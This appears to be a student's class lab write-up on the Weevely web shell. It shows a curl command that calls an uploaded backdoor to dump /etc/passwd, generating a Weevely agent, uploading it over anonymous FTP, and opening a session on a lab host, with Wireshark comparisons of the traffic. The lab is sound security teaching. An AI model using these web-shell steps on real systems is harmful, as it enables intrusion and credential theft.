# Class Activity 8.1 - Weevely

Notes: Webshells like simple-backdoor.php are effective but are not terribly stealthy.  Basic IDS/IPS systems will be able to detect "shell-like" behavior by seeing content that looks like commands, prompts and sensitive files like /etc/passwd.

Wireshark Capture of traditional webshell

Target pippin with a traditional webshell (one without encryption or obfuscation).  Capture a dump of /etc/passwd using Wireshark on your interface.

 
***
### Webshell

1. Open wireshart set TCP display filter, and start scan

2. in kali run `curl http://10.0.5.25/upload/simple-backdoor.php?cmd=cat+/etc/passwd`

3. 
<img width="1339" height="788" alt="image" src="https://github.com/user-attachments/assets/eb5c49d1-d9be-42a2-a307-5951f16fd957" />

### Weevly

1. Investigate weevely (a tool in kali). 

Weevely is a web shell designed for post-exploitation purposes that can be extended over the network at runtime. Weevely is an advanced web shell, whereby shell instances can be 'managed' as an agent instance. The initial PHP script creates a functional backdoor for dynamic remote administration and utilizes obfuscated request traffic to avoid detection. 

2. Create a php agent that is uniquely named, upload the agent to pippin and carry on a session similar to the one shown in the screenshot.  Provide a screenshot of your session.

password: pergrin.took 1Tookie

`weevely -h`

[+] Generate new agent
    weevely generate <password> <path>

`weevely generate roxi ina.php`

ftp in, anonymous and no password

```sh 
ftp 10.0.5.25
cd upload
put ina.php
```

<img width="284" height="139" alt="image" src="https://github.com/user-attachments/assets/c7816c21-dc09-4972-8830-0437699baa43" />

## ERROR

start agent session

weevely <URL> <password> [cmd]

<img width="947" height="588" alt="image" src="https://github.com/user-attachments/assets/b998adfd-8332-44a0-8f7f-ab141cd2408a" />

### Fix

https://medium.com/@hackmyth24/fixing-weevely-on-kali-linux-python-3-13-complete-guide-d3c76ddd476d

Do steps 1-6
`python /opt/weevely/weevely-src/weevely.py http://10.0.5.25/upload/ina.php roxi
`
<img width="946" height="574" alt="image" src="https://github.com/user-attachments/assets/a42ead57-e3c3-404d-b72f-850b6a9cb87f" />

### Wireshark

displays the encoded tcp stream from a weevely dump of /etc/passwd. Make sure to use a capture filter of port 80, to limit traffic.

1. Start Wireshark and filter port 80

2. It is encrypted because of weevely

<img width="1377" height="735" alt="image" src="https://github.com/user-attachments/assets/c65dd34e-937c-4440-83f0-d57cbca0e5b9" />



***
### Deliverable 1.

<img width="1339" height="788" alt="image" src="https://github.com/user-attachments/assets/f31d506d-1223-41a2-b6a9-3e88d21f89e6" />

### Deliverable 2. 

<img width="946" height="574" alt="image" src="https://github.com/user-attachments/assets/2d40b725-399f-4628-b261-c97d6e797344" />

### Deliverable 3. 

<img width="1377" height="735" alt="image" src="https://github.com/user-attachments/assets/2f066e4e-9d51-40bb-bc35-0cafb177d2a4" />
